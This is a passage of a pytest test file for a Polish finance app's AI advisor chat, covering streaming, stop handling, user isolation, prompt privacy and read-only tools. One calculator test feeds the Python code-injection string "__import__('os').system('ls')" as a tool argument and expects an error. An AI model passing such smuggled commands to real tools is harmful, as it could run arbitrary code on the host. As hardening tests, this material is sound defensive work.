"""Advisor: chats, streaming, tools, snapshot, stats. Sections follow openspec/specs/advisor.

No test needs Ollama except the one marked `ollama`; the LLM is a scripted FakeLLM."""

import datetime as dt
import json
import threading
import time
from decimal import Decimal
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import func, select
from sqlalchemy import update as sa_update
from sqlalchemy.exc import IntegrityError
from sqlalchemy.orm import Session

from coffer.accounts.models import User
from coffer.accounts.tokens import SESSION_COOKIE
from coffer.advisor import llm as llm_module
from coffer.advisor.llm import (
    Chunk,
    FakeLLM,
    Final,
    LLMError,
    ModelInfo,
    OllamaLLM,
    Stats,
    ToolRequest,
    get_llm,
)
from coffer.advisor.models import Chat, LlmCall, Message, ToolCall
from coffer.cash.models import OpeningBalance
from coffer.main import app
from coffer.portfolio.models import Holding
from coffer.profile.models import InvestmentProfile
from coffer.transactions.models import Transaction
from tests.conftest import add_tx

BUSY = "Stocky wciąż odpowiada. Poczekaj albo zatrzymaj odpowiedź."
OFFLINE = "Stocky jest offline. Uruchom Ollamę (`ollama serve`) i odśwież stronę."
NO_MODEL = "Brak modelu obsługującego narzędzia. Zainstaluj np. `ollama pull qwen3:8b`."
FAILED = "Stocky nie mógł dokończyć odpowiedzi. Spróbuj ponownie."
NOT_FOUND = "Nie znaleziono czatu."
M8 = ModelInfo("qwen3:8b", True)
M9 = ModelInfo("qwen3.5:9b", True)


# --- helpers ---


@pytest.fixture
def llm():
    fake = FakeLLM(models=[M8, M9])
    app.dependency_overrides[get_llm] = lambda: fake
    yield fake
    app.dependency_overrides.pop(get_llm, None)


def text_turn(*parts: str, stats: Stats | None = None) -> list:
    return [*(Chunk(text=p) for p in parts), Chunk(final=Final(stats=stats or Stats()))]


def tool_turn(name: str, args: dict, call_id: str = "c1", text: str = "", stats=None) -> list:
    items = [Chunk(text=text)] if text else []
    items.append(Chunk(final=Final([ToolRequest(call_id, name, args)], stats or Stats())))
    return items


def parse_sse(body: str) -> list[tuple[str, dict]]:
    out = []
    for block in body.split("\n\n"):
        event, data = None, None
        for line in block.split("\n"):
            if line.startswith("event:"):
                event = line[6:].strip()
            elif line.startswith("data:"):
                data = json.loads(line[5:].strip())
        if event:
            out.append((event, data))
    return out


def send(client: TestClient, content: str, **kw) -> tuple[int, list[tuple[str, dict]], Any]:
    r = client.post("/api/advisor/messages", json={"content": content, **kw})
    events = parse_sse(r.text) if r.status_code == 200 else []
    return r.status_code, events, r


def kinds(events) -> list[str]:
    return [e for e, _ in events]


def one(events, name: str) -> dict:
    found = [d for e, d in events if e == name]
    assert len(found) == 1, (name, kinds(events))
    return found[0]


def chat_id_of(events) -> int:
    return one(events, "chat")["chat_id"]


def count(db: Session, model, *where) -> int:
    db.expire_all()
    return db.scalar(select(func.count()).select_from(model).where(*where)) or 0


def tool_results(events) -> list[dict]:
    return [d for e, d in events if e == "tool_result"]


def seed_spending(db: Session, user: User, category_id) -> None:
    food, transport = category_id("Jedzenie"), category_id("Transport")
    add_tx(db, user, dt.date(2026, 8, 5), "-100.10", food)
    add_tx(db, user, dt.date(2026, 9, 6), "-250.25", food)
    add_tx(db, user, dt.date(2026, 10, 7), "-0.07", food)
    add_tx(db, user, dt.date(2026, 10, 8), "-40.00", transport)
    add_tx(db, user, dt.date(2026, 7, 31), "-999.00", food)  # outside the range


def make_chat(db: Session, user: User, title="Czat") -> Chat:
    chat = Chat(user_id=user.id, title=title, model="qwen3:8b")
    db.add(chat)
    db.commit()
    return chat


# --- Data model: CHECK constraints ---


def _message(chat: Chat, **kw) -> Message:
    base = {"user_id": chat.user_id, "chat_id": chat.id, "seq": 1, "role": "user", "content": "x"}
    return Message(**{**base, **kw})


@pytest.mark.parametrize("kw", [{"role": "system"}, {"status": "done"}])
def test_message_checks_reject_bad_role_and_status(db: Session, user: User, kw) -> None:
    chat = make_chat(db, user)
    db.add(_message(chat, **kw))
    with pytest.raises(IntegrityError):
        db.commit()
    db.rollback()


def test_llm_call_status_check(db: Session, user: User) -> None:
    chat = make_chat(db, user)
    msg = _message(chat, role="assistant")
    db.add(msg)
    db.commit()
    db.add(
        LlmCall(
            user_id=user.id,
            chat_id=chat.id,
            message_id=msg.id,
            seq=1,
            model="m",
            prompt_version="1",
            request={},
            response={},
            status="weird",
        )
    )
    with pytest.raises(IntegrityError):
        db.commit()
    db.rollback()


def test_tool_call_status_check(db: Session, user: User) -> None:
    chat = make_chat(db, user)
    msg = _message(chat, role="assistant")
    db.add(msg)
    db.commit()
    call = LlmCall(
        user_id=user.id,
        chat_id=chat.id,
        message_id=msg.id,
        seq=1,
        model="m",
        prompt_version="1",
        request={},
        response={},
    )
    db.add(call)
    db.commit()
    db.add(
        ToolCall(
            user_id=user.id,
            chat_id=chat.id,
            message_id=msg.id,
            llm_call_id=call.id,
            call_id="c",
            name="calculate",
            source="builtin",
            args={},
            result={},
            status="pending",
            duration_ms=1,
        )
    )
    with pytest.raises(IntegrityError):
        db.commit()
    db.rollback()


def test_message_seq_unique_per_chat(db: Session, user: User) -> None:
    chat = make_chat(db, user)
    db.add_all([_message(chat), _message(chat)])
    with pytest.raises(IntegrityError):
        db.commit()
    db.rollback()


# --- Security ---


@pytest.mark.parametrize(
    "method,path",
    [
        ("GET", "/api/advisor/status"),
        ("GET", "/api/advisor/chats"),
        ("GET", "/api/advisor/chats/1"),
        ("PATCH", "/api/advisor/chats/1"),
        ("DELETE", "/api/advisor/chats/1"),
        ("POST", "/api/advisor/chats/1/stop"),
        ("GET", "/api/advisor/chats/1/advanced"),
        ("POST", "/api/advisor/messages"),
    ],
)
def test_advisor_endpoints_require_login(client: TestClient, llm, method, path) -> None:
    assert client.request(method, path, json={"content": "x"}).status_code == 401


# --- Requirement: Saved chats / Chat title ---


def test_chat_appears_after_first_message(auth_client, llm, db) -> None:
    llm.turns = [text_turn("Cześć!")]
    code, events, _ = send(auth_client, "Podsumuj mój ostatni miesiąc")
    assert code == 200
    cid = chat_id_of(events)
    assert one(events, "chat")["title"] == "Podsumuj mój ostatni miesiąc"
    chats = auth_client.get("/api/advisor/chats").json()
    assert [c["id"] for c in chats] == [cid]
    assert chats[0]["title"] == "Podsumuj mój ostatni miesiąc"
    updated = dt.datetime.fromisoformat(chats[0]["updated_at"])
    assert updated.date() == dt.datetime.now(updated.tzinfo).date()


def test_chats_listed_most_recent_first(auth_client, llm) -> None:
    llm.turns = [text_turn("a"), text_turn("b"), text_turn("c")]
    first = chat_id_of(send(auth_client, "pierwszy")[1])
    second = chat_id_of(send(auth_client, "drugi")[1])
    assert [c["id"] for c in auth_client.get("/api/advisor/chats").json()] == [second, first]
    send(auth_client, "znowu pierwszy", chat_id=first)
    assert [c["id"] for c in auth_client.get("/api/advisor/chats").json()] == [first, second]


def test_stored_conversation_is_returned(auth_client, llm) -> None:
    llm.turns = [text_turn("Odpo", "wiedź")]
    cid = chat_id_of(send(auth_client, "Pytanie")[1])
    detail = auth_client.get(f"/api/advisor/chats/{cid}").json()
    assert [(m["role"], m["content"], m["status"]) for m in detail["messages"]] == [
        ("user", "Pytanie", "complete"),
        ("assistant", "Odpowiedź", "complete"),
    ]


def test_second_message_continues_same_chat(auth_client, llm, db) -> None:
    llm.turns = [text_turn("a"), text_turn("b")]
    cid = chat_id_of(send(auth_client, "jeden")[1])
    code, events, _ = send(auth_client, "dwa", chat_id=cid)
    assert code == 200 and one(events, "chat")["chat_id"] == cid
    assert count(db, Chat) == 1 and count(db, Message) == 4
    roles = [m["role"] for m in auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]]
    assert roles == ["user", "assistant", "user", "assistant"]
    # the history sent to the model contains the earlier turn
    sent = json.dumps(llm.requests[1].messages, ensure_ascii=False)
    assert "jeden" in sent and "dwa" in sent


def test_long_first_message_title_is_shortened(auth_client, llm) -> None:
    llm.turns = [text_turn("ok")]
    content = "".join(str(i % 10) for i in range(150))
    cid = chat_id_of(send(auth_client, content)[1])
    title = auth_client.get(f"/api/advisor/chats/{cid}").json()["title"]
    assert title == content[:60] + "…"


def test_title_collapses_whitespace_and_60_chars_not_shortened(auth_client, llm) -> None:
    llm.turns = [text_turn("ok"), text_turn("ok")]
    cid = chat_id_of(send(auth_client, "  Ile   wydałem\n\n na  jedzenie? ")[1])
    assert (
        auth_client.get(f"/api/advisor/chats/{cid}").json()["title"] == "Ile wydałem na jedzenie?"
    )
    exact = "x" * 60
    cid2 = chat_id_of(send(auth_client, exact)[1])
    assert auth_client.get(f"/api/advisor/chats/{cid2}").json()["title"] == exact


def test_rename_and_delete(auth_client, llm, db) -> None:
    llm.turns = [text_turn("a"), text_turn("b")]
    keep = chat_id_of(send(auth_client, "zostaje")[1])
    gone = chat_id_of(send(auth_client, "do usunięcia")[1])
    r = auth_client.patch(f"/api/advisor/chats/{keep}", json={"title": "  Wakacje 2027 "})
    assert r.status_code == 200 and r.json()["title"] == "Wakacje 2027"
    assert auth_client.delete(f"/api/advisor/chats/{gone}").status_code == 204
    titles = [c["title"] for c in auth_client.get("/api/advisor/chats").json()]
    assert titles == ["Wakacje 2027"]
    assert auth_client.get(f"/api/advisor/chats/{gone}").status_code == 404
    assert count(db, Message, Message.chat_id == gone) == 0
    assert count(db, LlmCall, LlmCall.chat_id == gone) == 0
    assert count(db, Message, Message.chat_id == keep) == 2


@pytest.mark.parametrize("title", ["   ", "", "x" * 81])
def test_invalid_rename_is_422_and_title_unchanged(auth_client, llm, title) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "Tytuł")[1])
    r = auth_client.patch(f"/api/advisor/chats/{cid}", json={"title": title})
    assert r.status_code == 422
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["title"] == "Tytuł"


def test_rename_80_chars_ok(auth_client, llm) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "t")[1])
    r = auth_client.patch(f"/api/advisor/chats/{cid}", json={"title": "y" * 80})
    assert r.status_code == 200


def test_isolation_every_chat_endpoint_is_404_for_another_user(
    auth_client, other_auth_client, llm, db
) -> None:
    llm.turns = [text_turn("odpowiedź A")]
    cid = chat_id_of(send(auth_client, "tajne pytanie A")[1])
    b = other_auth_client
    base = f"/api/advisor/chats/{cid}"
    assert b.get(base).status_code == 404
    assert b.patch(base, json={"title": "Hacked"}).status_code == 404
    assert b.get(base + "/advanced").status_code == 404
    assert b.post(base + "/stop").status_code == 404
    assert b.delete(base).status_code == 404
    code, _, r = send(b, "wiadomość do cudzego czatu", chat_id=cid)
    assert code == 404 and r.json()["detail"] == NOT_FOUND
    assert b.get("/api/advisor/chats").json() == []
    detail = auth_client.get(base).json()
    assert detail["title"] == "tajne pytanie A"
    assert len(detail["messages"]) == 2
    assert count(db, Message) == 2


def test_stop_of_a_missing_chat_is_404(auth_client, llm) -> None:
    assert auth_client.post("/api/advisor/chats/99999/stop").status_code == 404


def test_nonexistent_chat_is_404_with_polish_message(auth_client, llm) -> None:
    r = auth_client.get("/api/advisor/chats/99999")
    assert r.status_code == 404 and r.json()["detail"] == NOT_FOUND


# --- Requirement: Streaming answers ---


def test_answer_streams_in_and_is_saved_with_usage(auth_client, llm, db) -> None:
    llm.turns = [text_turn("Pod", "sumo", "wanie", stats=Stats(120, 30, 2000, 100, 1500))]
    code, events, _ = send(auth_client, "Podsumuj mój ostatni miesiąc")
    assert code == 200
    names = kinds(events)
    assert names[0] == "chat" and names[1] == "user_message" and names[-1] == "done"
    assert [d["delta"] for e, d in events if e == "text"] == ["Pod", "sumo", "wanie"]
    done = one(events, "done")
    assert done["status"] == "complete"
    assert done["usage"]["prompt_tokens"] == 120 and done["usage"]["completion_tokens"] == 30
    cid = chat_id_of(events)
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["content"] == "Podsumowanie" and msgs[1]["id"] == done["message_id"]
    assert msgs[0]["id"] == one(events, "user_message")["id"]


def test_message_is_trimmed_and_bounds_4000(auth_client, llm, db) -> None:
    llm.turns = [text_turn("a")]
    code, events, _ = send(auth_client, "  " + "z" * 4000 + "  ")
    assert code == 200
    cid = chat_id_of(events)
    assert (
        auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][0]["content"] == "z" * 4000
    )


@pytest.mark.parametrize("content", ["z" * 4001, "", "   \n  "])
def test_invalid_message_is_422_and_stores_nothing(auth_client, llm, db, content) -> None:
    code, _, _ = send(auth_client, content)
    assert code == 422
    assert count(db, Chat) == 0 and count(db, Message) == 0
    assert llm.requests == []


def test_invalid_message_in_existing_chat_stores_nothing(auth_client, llm, db) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "start")[1])
    assert send(auth_client, "q" * 4001, chat_id=cid)[0] == 422
    assert count(db, Message) == 2


def test_empty_new_chat_not_saved_when_ollama_offline(auth_client, llm, db) -> None:
    llm.offline = True
    code, _, r = send(auth_client, "Cześć")
    assert code == 503 and r.json()["detail"] == OFFLINE
    assert count(db, Chat) == 0 and count(db, Message) == 0
    assert auth_client.get("/api/advisor/chats").json() == []


# --- Requirement: One answer at a time / Stop ---


class Gate:
    """Blocks a scripted LLM turn mid-answer until the test releases it."""

    def __init__(self) -> None:
        self.reached = threading.Event()
        self.release = threading.Event()

    def __call__(self) -> None:
        self.reached.set()
        self.release.wait(10)


def post_in_thread(client: TestClient, content: str, **kw):
    box: dict = {}

    def run() -> None:
        box["resp"] = client.post("/api/advisor/messages", json={"content": content, **kw})

    t = threading.Thread(target=run)
    t.start()
    return t, box


def test_second_message_during_an_answer_is_409(auth_client, llm, db) -> None:
    gate = Gate()
    llm.turns = [[Chunk(text="Pi"), gate, Chunk(text="sze"), Chunk(final=Final())]]
    t, box = post_in_thread(auth_client, "pierwsze")
    assert gate.reached.wait(10)
    chats_before = count(db, Chat)
    messages_before = count(db, Message)
    code, _, r = send(auth_client, "drugie, nowy czat")
    assert code == 409 and r.json()["detail"] == BUSY
    cid = auth_client.get("/api/advisor/chats").json()[0]["id"]
    code, _, r = send(auth_client, "drugie, ten sam czat", chat_id=cid)
    assert code == 409
    assert count(db, Chat) == chats_before and count(db, Message) == messages_before
    gate.release.set()
    t.join(10)
    assert box["resp"].status_code == 200
    # the user can send again afterwards
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "trzecie", chat_id=cid)[0] == 200


def test_other_user_can_answer_while_first_is_running(auth_client, other_auth_client, llm) -> None:
    gate = Gate()
    llm.turns = [[gate, Chunk(text="A"), Chunk(final=Final())], text_turn("B")]
    t, _ = post_in_thread(auth_client, "A pyta")
    assert gate.reached.wait(10)
    assert send(other_auth_client, "B pyta")[0] == 200
    gate.release.set()
    t.join(10)


def test_stop_mid_answer_keeps_partial_text(auth_client, llm, db) -> None:
    gate = Gate()
    llm.turns = [
        [
            Chunk(text="Częściowa"),
            gate,
            Chunk(text=" reszta"),
            Chunk(text=" jeszcze"),
            Chunk(final=Final()),
        ]
    ]
    t, box = post_in_thread(auth_client, "pisz długo")
    assert gate.reached.wait(10)
    cid = auth_client.get("/api/advisor/chats").json()[0]["id"]
    assert auth_client.post(f"/api/advisor/chats/{cid}/stop").status_code == 204
    gate.release.set()
    t.join(10)
    events = parse_sse(box["resp"].text)
    assert one(events, "done")["status"] == "stopped"
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["status"] == "stopped"
    assert msgs[1]["content"].startswith("Częściowa")
    assert "jeszcze" not in msgs[1]["content"]
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "dalej", chat_id=cid)[0] == 200


def test_stop_starts_no_further_tool_calls(auth_client, llm) -> None:
    gate = Gate()
    llm.turns = [
        [gate, Chunk(final=Final([ToolRequest("c1", "calculate", {"expression": "1+1"})]))],
        text_turn("nie powinno być"),
    ]
    t, box = post_in_thread(auth_client, "licz")
    assert gate.reached.wait(10)
    cid = auth_client.get("/api/advisor/chats").json()[0]["id"]
    auth_client.post(f"/api/advisor/chats/{cid}/stop")
    gate.release.set()
    t.join(10)
    events = parse_sse(box["resp"].text)
    assert "tool_call" not in kinds(events)
    assert one(events, "done")["status"] == "stopped"


def test_stop_when_nothing_runs_is_204(auth_client, llm) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "x")[1])
    assert auth_client.post(f"/api/advisor/chats/{cid}/stop").status_code == 204


# --- Requirement: Failed answer ---


def test_ollama_stops_mid_answer(auth_client, llm, db) -> None:
    llm.turns = [[Chunk(text="Zaczynam"), LLMError("connection dropped")]]
    code, events, _ = send(auth_client, "pytanie")
    assert code == 200
    assert one(events, "error")["message"] == FAILED
    assert "done" not in kinds(events) or one(events, "done")["status"] == "failed"
    cid = chat_id_of(events)
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert [(m["role"], m["status"]) for m in msgs] == [
        ("user", "complete"),
        ("assistant", "failed"),
    ]
    assert msgs[0]["content"] == "pytanie" and msgs[1]["content"] == "Zaczynam"
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "jeszcze raz", chat_id=cid)[0] == 200  # not stuck busy


# --- Requirement: Financial snapshot (F32) ---


def system_text(request) -> str:
    return "\n".join(m["content"] for m in request.messages if m["role"] == "system")


def test_question_answered_from_the_snapshot(auth_client, llm, db, user) -> None:
    db.add(
        InvestmentProfile(user_id=user.id, horizon="long", risk="low", preferred_classes=["etf"])
    )
    db.commit()
    llm.turns = [text_turn("Masz profil.")]
    cid = chat_id_of(send(auth_client, "Jaki mam profil inwestycyjny?")[1])
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    request = json.dumps(adv["llm_calls"][0]["request"], ensure_ascii=False)
    assert "długi" in request and "niska" in request and "ETF" in request
    assert dt.date.today().isoformat()[:4] in request  # today's date is part of the snapshot


def test_snapshot_contains_last_full_month_and_top_positions(
    auth_client, llm, db, user, category_id
):
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-321.45", category_id("Jedzenie"))
    for i in range(12):
        db.add(
            Holding(
                user_id=user.id,
                name=f"Fundusz{i:02d}",
                asset_class="etf",
                quantity=Decimal("1"),
                purchase_price=Decimal(100 + i),
                manual_value=Decimal(100 * (i + 1)),
            )
        )
    db.commit()
    llm.turns = [text_turn("ok")]
    send(auth_client, "Cześć")
    system = system_text(llm.requests[0])
    assert "321.45" in system
    assert system.count("Fundusz") == 10  # the 10 largest positions only
    assert "Fundusz11" in system and "Fundusz00" not in system


def test_new_user_with_no_data_snapshot_says_everything_is_empty(auth_client, llm) -> None:
    llm.turns = [text_turn("Dodaj dane.")]
    code, events, _ = send(auth_client, "Jak mi idzie?")
    assert code == 200 and one(events, "done")["status"] == "complete"
    system = system_text(llm.requests[0])
    assert system.count("Brak") >= 3  # profile, last month, positions


# --- Requirement: Read-only data tools / Computed numbers ---


def test_spending_question_uses_tool_and_matches_summary_to_the_grosz(
    auth_client, llm, db, user, category_id
) -> None:
    seed_spending(db, user, category_id)
    args = {"from_month": "2026-08", "to_month": "2026-10"}
    llm.turns = [
        tool_turn("spending_by_category", args, text="Sprawdzę. "),
        text_turn("Wydałeś 350.42 zł."),
    ]
    code, events, _ = send(auth_client, "Ile wydałem na jedzenie od sierpnia do października 2026?")
    assert code == 200
    call = one(events, "tool_call")
    assert call["name"] == "spending_by_category" and call["args"] == args
    assert call["label"] == "Liczę wydatki według kategorii" and call["source"] == "builtin"
    res = one(events, "tool_result")
    assert res["status"] == "ok" and res["call_id"] == call["call_id"]
    food = next(c for c in res["result"]["categories"] if c["category"] == "Jedzenie")
    summary_total = Decimal("0")
    for month in ("2026-08", "2026-09", "2026-10"):
        s = auth_client.get(f"/api/budget/{month}").json()
        summary_total += sum(
            Decimal(c["expenses"]) for c in s["by_category"] if c["category_name"] == "Jedzenie"
        )
    assert isinstance(food["total"], str)  # money as a decimal string
    assert Decimal(food["total"]) == summary_total == Decimal("350.42")
    assert Decimal(res["result"]["total_expenses"]) == Decimal("390.42")
    assert res["result"]["currency"] == "PLN"
    # the model received the result and the answer continued
    assert any(m["role"] == "tool" for m in llm.requests[1].messages)
    assert one(events, "done")["status"] == "complete"
    # tool event comes before the final text
    assert kinds(events).index("tool_call") < kinds(events).index("tool_result")


def test_month_summary_tool_equals_budget_endpoint(auth_client, llm, db, user, category_id) -> None:
    seed_spending(db, user, category_id)
    llm.turns = [tool_turn("get_month_summary", {"month": "2026-10"}), text_turn("ok")]
    events = send(auth_client, "Podsumuj październik")[1]
    result = one(events, "tool_result")["result"]
    s = auth_client.get("/api/budget/2026-10").json()
    for key in ("income", "expenses", "balance", "surplus"):
        assert result[key] == s[key]


def test_tool_calls_are_saved_and_shown_in_place(auth_client, llm, db, user, category_id) -> None:
    seed_spending(db, user, category_id)
    args = {"month": "2026-10"}
    llm.turns = [tool_turn("get_month_summary", args, text="Sprawdzam. "), text_turn("Gotowe.")]
    events = send(auth_client, "Podsumuj")[1]
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert len(msg["tool_calls"]) == 1
    tc = msg["tool_calls"][0]
    assert tc["name"] == "get_month_summary" and tc["label"] == "Sprawdzam podsumowanie miesiąca"
    assert tc["args"] == args and tc["status"] == "ok" and tc["duration_ms"] >= 0
    assert tc["text_offset"] == len("Sprawdzam. ")
    assert tc["result"]["month"] == "2026-10"


def test_calculator_exact_and_invalid_expression_is_an_error_result(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("calculate", {"expression": "12500 * 0.19"}),
        tool_turn("calculate", {"expression": "__import__('os').system('ls')"}, call_id="c2"),
        text_turn("ok"),
    ]
    code, events, _ = send(auth_client, "Policz 19% z 12500")
    assert code == 200
    ok, bad = tool_results(events)
    assert ok["status"] == "ok" and ok["result"]["result"] == "2375.00"
    assert bad["status"] == "error" and bad["result"].get("error")
    assert one(events, "done")["status"] == "complete"


def test_savings_plan_tool(auth_client, llm) -> None:
    llm.turns = [tool_turn("savings_plan", {"goal": "20000", "months": 24}), text_turn("ok")]
    res = tool_results(send(auth_client, "Ile odkładać?")[1])[0]
    assert res["status"] == "ok" and res["result"]["monthly_amount"] == "833.33"


def test_invalid_arguments_fail_the_call_but_answer_continues(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("spending_by_category", {"from_month": "2026-13", "to_month": "2026-14"}),
        text_turn("Nie udało się, ale odpowiadam."),
    ]
    code, events, _ = send(auth_client, "Ile wydałem?")
    assert code == 200
    res = one(events, "tool_result")
    assert res["status"] == "error" and res["result"]["error"]
    tool_msgs = [m for m in llm.requests[1].messages if m["role"] == "tool"]
    assert (
        len(tool_msgs) == 1
        and "error" in tool_msgs[0]["content"].lower()
        or "błąd" in str(tool_msgs)
    )
    done = one(events, "done")
    assert done["status"] == "complete"
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["content"] == "Nie udało się, ale odpowiadam."
    assert msg["tool_calls"][0]["status"] == "error"


def test_unknown_tool_is_an_error_result(auth_client, llm) -> None:
    llm.turns = [tool_turn("delete_everything", {}), text_turn("ok")]
    events = send(auth_client, "x")[1]
    assert one(events, "tool_result")["status"] == "error"
    assert one(events, "done")["status"] == "complete"


def test_too_many_rounds_then_final_answer_without_tools(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("calculate", {"expression": f"{i}+1"}, call_id=f"c{i}") for i in range(6)
    ] + [text_turn("Podsumowanie końcowe.")]
    code, events, _ = send(auth_client, "Licz bez końca")
    assert code == 200
    assert len(tool_results(events)) == 6
    assert len(llm.requests) == 7
    assert all(r.tools for r in llm.requests[:6])
    assert llm.requests[6].tools == []  # the final call is made without tools
    assert [d["delta"] for e, d in events if e == "text"] == ["Podsumowanie końcowe."]
    assert one(events, "done")["status"] == "complete"


def test_model_ignoring_the_limit_cannot_run_a_seventh_tool(auth_client, llm) -> None:
    llm.turns = [tool_turn("calculate", {"expression": "1+1"}, call_id=f"c{i}") for i in range(8)]
    code, events, _ = send(auth_client, "Licz bez końca")
    assert code == 200
    assert len(tool_results(events)) <= 6


def test_tool_isolation_search_returns_only_own_transactions(
    auth_client, other_auth_client, llm, db, user, category_id
) -> None:
    other = db.scalars(select(User).where(User.email == "other@example.com")).one()
    for owner, desc in ((user, "BIEDRONKA moja"), (other, "BIEDRONKA cudza"), (other, "SEKRET B")):
        db.add(
            Transaction(
                user_id=owner.id,
                date=dt.date(2026, 10, 3),
                amount=Decimal("-10.00"),
                description=desc,
                category_id=category_id("Jedzenie"),
                source="manual",
            )
        )
    db.commit()
    llm.turns = [
        tool_turn("search_transactions", {"text": "BIEDRONKA"}),
        tool_turn("search_transactions", {}, call_id="c2"),
        text_turn("ok"),
    ]
    events = send(auth_client, "Znajdź Biedronkę")[1]
    first, second = tool_results(events)
    assert [t["description"] for t in first["result"]["transactions"]] == ["BIEDRONKA moja"]
    assert [t["description"] for t in second["result"]["transactions"]] == ["BIEDRONKA moja"]
    assert "cudza" not in json.dumps(events) and "SEKRET" not in json.dumps(events)


def test_search_transactions_limit_50_and_no_ids(auth_client, llm, db, user, category_id) -> None:
    for i in range(55):
        add_tx(db, user, dt.date(2026, 10, 1 + i % 28), "-1.00", category_id("Jedzenie"))
    llm.turns = [tool_turn("search_transactions", {"limit": 50}), text_turn("ok")]
    res = one(send(auth_client, "wszystko")[1], "tool_result")["result"]
    assert len(res["transactions"]) == 50
    assert all("id" not in t and "user_id" not in t for t in res["transactions"])
    llm.turns = [tool_turn("search_transactions", {"limit": 51}), text_turn("ok")]
    res = one(send(auth_client, "więcej")[1], "tool_result")
    assert res["status"] == "error"


def test_portfolio_and_profile_tools_are_scoped_to_the_user(
    auth_client, other_auth_client, llm, db, user
) -> None:
    other = db.scalars(select(User).where(User.email == "other@example.com")).one()
    db.add(
        Holding(
            user_id=user.id,
            name="Moje ETF",
            asset_class="etf",
            quantity=Decimal("1"),
            purchase_price=Decimal("100.00"),
            manual_value=Decimal("120.00"),
        )
    )
    db.add(
        Holding(
            user_id=other.id,
            name="Cudze akcje",
            asset_class="stock",
            quantity=Decimal("1"),
            purchase_price=Decimal("5.00"),
            manual_value=Decimal("7.00"),
        )
    )
    db.add(
        InvestmentProfile(
            user_id=other.id, horizon="short", risk="high", preferred_classes=["crypto"]
        )
    )
    db.commit()
    llm.turns = [
        tool_turn("get_portfolio", {}),
        tool_turn("get_profile", {}, call_id="c2"),
        text_turn("ok"),
    ]
    events = send(auth_client, "Mój portfel")[1]
    blob = json.dumps(events, ensure_ascii=False)
    assert "Moje ETF" in blob
    assert "Cudze" not in blob and "crypto" not in blob and "short" not in blob


def test_data_stays_unchanged_after_tool_calls(auth_client, llm, db, user, category_id) -> None:
    seed_spending(db, user, category_id)
    db.add(
        Holding(
            user_id=user.id,
            name="ETF",
            asset_class="etf",
            quantity=Decimal("2"),
            purchase_price=Decimal("100.00"),
        )
    )
    db.add(
        InvestmentProfile(user_id=user.id, horizon="long", risk="low", preferred_classes=["etf"])
    )
    db.add(OpeningBalance(user_id=user.id, amount=Decimal("1000.00"), as_of=dt.date(2026, 1, 1)))
    db.commit()

    def state() -> dict:
        db.expire_all()
        return {
            "tx": sorted(
                (t.id, t.date, t.amount, t.description, t.category_id)
                for t in db.scalars(select(Transaction))
            ),
            "holdings": sorted(
                (h.id, h.name, h.quantity, h.purchase_price) for h in db.scalars(select(Holding))
            ),
            "profile": [
                (p.horizon, p.risk, p.preferred_classes)
                for p in db.scalars(select(InvestmentProfile))
            ],
            "opening": [(o.amount, o.as_of) for o in db.scalars(select(OpeningBalance))],
        }

    before = state()
    llm.turns = [
        tool_turn("get_month_summary", {"month": "2026-10"}, call_id="a"),
        tool_turn(
            "spending_by_category", {"from_month": "2026-08", "to_month": "2026-10"}, call_id="b"
        ),
        tool_turn("search_transactions", {"text": "x"}, call_id="c"),
        tool_turn("get_portfolio", {}, call_id="d"),
        tool_turn("get_profile", {}, call_id="e"),
        tool_turn("get_quote", {"symbol": "AAPL"}, call_id="f"),
        text_turn("koniec"),
    ]
    events = send(auth_client, "wszystko sprawdź")[1]
    assert len(tool_results(events)) == 6
    assert state() == before


# --- Requirement: Privacy of advisor data (N03) ---


def _keys(node, found=None):
    found = set() if found is None else found
    if isinstance(node, dict):
        for k, v in node.items():
            found.add(k)
            _keys(v, found)
    elif isinstance(node, list):
        for v in node:
            _keys(v, found)
    return found


def test_prompt_contents_have_no_email_token_or_ids(
    auth_client, llm, db, user, category_id
) -> None:
    seed_spending(db, user, category_id)
    db.add(
        Holding(
            user_id=user.id,
            name="ETF",
            asset_class="etf",
            quantity=Decimal("2"),
            purchase_price=Decimal("100.00"),
        )
    )
    db.commit()
    llm.turns = [
        tool_turn("search_transactions", {}),
        tool_turn("get_portfolio", {}, call_id="c2"),
        text_turn("ok"),
    ]
    cid = chat_id_of(send(auth_client, "Pokaż wszystko")[1])
    token = auth_client.cookies.get(SESSION_COOKIE)
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    assert len(adv["llm_calls"]) == 3
    for call in adv["llm_calls"]:
        raw = json.dumps(call["request"], ensure_ascii=False)
        assert user.email not in raw and "example.com" not in raw
        assert token and token not in raw
        assert not {k for k in _keys(call["request"]) if k == "id" or k.endswith("_id")}
    # tool results seen by the model
    for call in adv["llm_calls"][1:]:
        tool_msgs = [m for m in call["request"]["messages"] if m["role"] == "tool"]
        for m in tool_msgs:
            payload = json.loads(m["content"])
            assert not {k for k in _keys(payload) if k == "id" or k.endswith("_id")}


# --- Requirement: Thinking toggle / Model choice ---


def test_thinking_on_streams_and_stores_reasoning(auth_client, llm) -> None:
    llm.turns = [
        [
            Chunk(thinking="Myślę"),
            Chunk(thinking=" głośno"),
            Chunk(text="Odpowiedź"),
